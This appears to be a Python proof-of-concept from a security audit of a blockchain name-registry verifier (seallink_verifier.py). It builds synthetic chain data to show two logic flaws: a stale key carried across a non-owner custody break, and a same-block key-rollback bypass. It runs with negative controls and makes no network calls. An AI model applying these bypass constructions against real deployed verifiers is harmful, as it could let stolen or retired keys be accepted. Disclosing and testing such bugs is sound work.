#!/usr/bin/env python3
"""
PoC for H-S2-09 (Class I, HIGH):
SL-IDEN-004 `recent_block_height` Continuity Walk Defects in `tools/seallink_verifier.py:3796-3820`:
  1. Sub-exploit A (L3796-3802): `resolve_role_policy` fails to reset `baseline_entry = None` on
     non-owner-authored updates (`P1 -> P2` transfer, custody break, or non-SIGHASH_ALL inert `{}`)
     at `uh <= recent_block_height`. Pre-transfer/pre-theft `baseline_entry = K1` leaks across the
     custody break into `P2`, ADMITTING `recent_block_height = h_transfer` even though at `h_transfer`
     the name was newly transferred with an inert `{}` value (`writer_verified = False`)!
  2. Sub-exploit B (L3812-3815): Same-block `K1 -> K2 -> K1` rollback at `uh == recent_block_height`
     silently overwrites `baseline_entry` (`K1 -> K2 -> K1`) without setting `role_changed = True`,
     ADMITTING `K1` on a cold verifier while a stateful verifier observing `K2` refuses `NAME_ROLE_CHANGED`!
"""
from __future__ import annotations

import json
from pathlib import Path
import sys

from jsonschema import Draft202012Validator
from referencing import Registry, Resource
from referencing.jsonschema import DRAFT202012

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _validate_chainview_schema(cv_raw: dict) -> list[str]:
    resources = []
    for sp in list((ROOT / "schemas").glob("*.schema.json")) + list((ROOT / "conformance" / "schemas").glob("*.schema.json")):
        doc = json.loads(sp.read_text(encoding="utf-8"))
        resources.append((doc["$id"], Resource.from_contents(doc, default_specification=DRAFT202012)))
    cv_doc = json.loads((ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text(encoding="utf-8"))
    val = Draft202012Validator(cv_doc, registry=Registry().with_resources(resources))
    return [e.message for e in val.iter_errors(cv_raw)]


def _base_cv(gen: str, tip_h: int, blocks: dict[str, int], names: dict) -> dict:
    tip_hash = next(bh for bh, h in blocks.items() if h == tip_h)
    now = 1700010000
    return {
        "network": "regtest",
        "genesis": gen,
        "tip_height": tip_h,
        "tip_hash": tip_hash,
        "now": now,
        "clock_watermark": now - 10,
        "tip_header_time": now - 60,
        "tip_first_sight": now - 60,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "best_header_height": tip_h,
        "comparison_peers": [{"id": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": tip_hash, "now": now},
            "end": {"height": tip_h, "hash": tip_hash, "now": now},
        },
        "blocks": blocks,
        "names": names,
        "txs": {},
    }


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"
    gen = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
    v = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=gen, enforce_schemas=True, require_jsonschema=True)

    pol1 = {"kind": "key", "pk": sl.compressed_pubkey(sl.sha256(b"h-s2-09-p1"))}
    pol2 = {"kind": "key", "pk": sl.compressed_pubkey(sl.sha256(b"h-s2-09-p2"))}
    spk1, _ = sl.compile_script_policy(pol1)
    spk2, _ = sl.compile_script_policy(pol2)
    k1 = sl.xonly_pubkey(sl.sha256(b"h-s2-09-k1"))
    k2 = sl.xonly_pubkey(sl.sha256(b"h-s2-09-k2"))

    bh100 = sl.sha256(b"h-s2-09-b100").hex()
    bh105 = sl.sha256(b"h-s2-09-b105").hex()
    bh106 = sl.sha256(b"h-s2-09-b106").hex()
    bh110 = sl.sha256(b"h-s2-09-b110").hex()
    blocks = {bh100: 100, bh105: 105, bh106: 106, bh110: 110}

    # =========================================================================
    # SUB-EXPLOIT A: Non-owner-authored custody break (P1 -> P2, 0x82) at h=105
    # fails to reset baseline_entry -> pre-theft K1 leaks into P2 at h=105!
    # =========================================================================
    nm_a = "id/leak-baseline"
    t0, t1, t2 = sl.sha256(b"a-t0").hex(), sl.sha256(b"a-t1").hex(), sl.sha256(b"a-t2").hex()
    val_k1 = sl.jcs_encode({"link": {"grant": k1}})
    val_k2 = sl.jcs_encode({"link": {"grant": k2}})
    updates_a = [
        {
            "op": "NAME_FIRSTUPDATE", "txid": t0, "vout": 0, "confirmed_height": 100, "block_hash": bh100,
            "owner_policy": pol1, "firstupdate_self_funded": True,
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=nm_a.encode(), rand=b"\x11" * 20, value=val_k1).hex(),
        },
        {
            # Non-SIGHASH_ALL (0x82) theft P1 -> P2 at h=105: owner_authored=False, custody_broken=True, inert {}!
            "op": "NAME_UPDATE", "txid": t1, "vout": 0, "confirmed_height": 105, "block_hash": bh105,
            "owner_policy": pol2,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk2, name=nm_a.encode(), value=b"{}").hex(),
            "prev_input": {"txid": t0, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x82]},
        },
        {
            # P2 sets link.grant = K1 at h=106 (AFTER recent_block_height=105!)
            "op": "NAME_UPDATE", "txid": t2, "vout": 0, "confirmed_height": 106, "block_hash": bh106,
            "owner_policy": pol2,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk2, name=nm_a.encode(), value=val_k1).hex(),
            "prev_input": {"txid": t1, "vout": 0, "witness_policy": pol2, "sighash_bytes": [0x01]},
        },
    ]
    cv_a = _base_cv(gen, 110, blocks, {nm_a: {"registration": {"txid": t0, "vout": 0}, "updates": updates_a}})
    assert not _validate_chainview_schema(cv_a)
    nrec_a, err_a = v.resolve_name(nm_a, sv.ChainView(cv_a))
    assert err_a is None and nrec_a is not None
    # Positive exploit: At h=105, id/leak-baseline had JUST been stolen to P2 with inert {} (writer_verified=False),
    # yet resolve_role_policy(recent_block_height=105) carries over stale baseline_entry=K1 from P1 and ADMITS!
    pol_res, rerr = v.resolve_role_policy(nrec_a, "grant", recent_block_height=105)
    assert (pol_res, rerr) == ({"m": 1, "pks": [k1]}, None), f"Expected Class I baseline carryover ADMIT, got {(pol_res, rerr)}"

    # Negative control for A: Confirm that at h=105 the name was indeed unverified / inert {} (NAME_WRITER_UNVERIFIED)
    _, hist_err_105 = v.resolve_name(nm_a, sv.ChainView(cv_a), at_height=105, require_writer=True)
    assert hist_err_105 == "NAME_WRITER_UNVERIFIED", f"Expected NAME_WRITER_UNVERIFIED at h=105, got {hist_err_105}"
    # And if u2 set K2 instead of K1, resolve_role_policy refuses NAME_ROLE_CHANGED (proving baseline was stale K1!)
    updates_a_ctrl = [updates_a[0], updates_a[1], {
        **updates_a[2],
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk2, name=nm_a.encode(), value=val_k2).hex(),
    }]
    cv_a_ctrl = _base_cv(gen, 110, blocks, {nm_a: {"registration": {"txid": t0, "vout": 0}, "updates": updates_a_ctrl}})
    nrec_ac, _ = v.resolve_name(nm_a, sv.ChainView(cv_a_ctrl))
    assert v.resolve_role_policy(nrec_ac, "grant", recent_block_height=105) == (None, "NAME_ROLE_CHANGED")

    # =========================================================================
    # SUB-EXPLOIT B: Same-block K1 -> K2 -> K1 rollback at uh == recent_block_height
    # overwrites baseline_entry without setting role_changed=True (L3812-3815)!
    # =========================================================================
    nm_b = "id/same-block-rollback"
    s0, s1, s2 = sl.sha256(b"b-s0").hex(), sl.sha256(b"b-s1").hex(), sl.sha256(b"b-s2").hex()
    updates_b = [
        {
            "op": "NAME_FIRSTUPDATE", "txid": s0, "vout": 0, "confirmed_height": 100, "block_hash": bh100,
            "owner_policy": pol1, "firstupdate_self_funded": True,
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=nm_b.encode(), rand=b"\x22" * 20, value=val_k1).hex(),
        },
        {
            # Block 105 tx #1: rotates K1 -> K2 (retiring K1!)
            "op": "NAME_UPDATE", "txid": s1, "vout": 0, "confirmed_height": 105, "block_hash": bh105,
            "owner_policy": pol1,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk1, name=nm_b.encode(), value=val_k2).hex(),
            "prev_input": {"txid": s0, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x01]},
        },
        {
            # Block 105 tx #2 (same block!): rolls back K2 -> K1!
            "op": "NAME_UPDATE", "txid": s2, "vout": 0, "confirmed_height": 105, "block_hash": bh105,
            "owner_policy": pol1,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk1, name=nm_b.encode(), value=val_k1).hex(),
            "prev_input": {"txid": s1, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x01]},
        },
    ]
    cv_b = _base_cv(gen, 110, blocks, {nm_b: {"registration": {"txid": s0, "vout": 0}, "updates": updates_b}})
    assert not _validate_chainview_schema(cv_b)
    nrec_b, err_b = v.resolve_name(nm_b, sv.ChainView(cv_b))
    assert err_b is None and nrec_b is not None

    # Positive exploit: Cold verifier at recent_block_height=105 overwrites baseline K1->K2->K1 and ADMITS!
    pol_b, rerr_b = v.resolve_role_policy(nrec_b, "grant", recent_block_height=105)
    assert (pol_b, rerr_b) == ({"m": 1, "pks": [k1]}, None), f"Expected Class I same-block K1->K2->K1 ADMIT, got {(pol_b, rerr_b)}"

    # Negative control for B: At recent_block_height=104 (1 block earlier), K1->K2->K1 IS rejected NAME_ROLE_CHANGED!
    assert v.resolve_role_policy(nrec_b, "grant", recent_block_height=104) == (None, "NAME_ROLE_CHANGED")

    print("PASS H-S2-09 (Class I, HIGH): Confirmed stale baseline_entry carryover across custody break at h<=recent_block (L3796-3802) AND same-block K1->K2->K1 rollback bypass at h==recent_block (L3812-3815).")


if __name__ == "__main__":
    main()
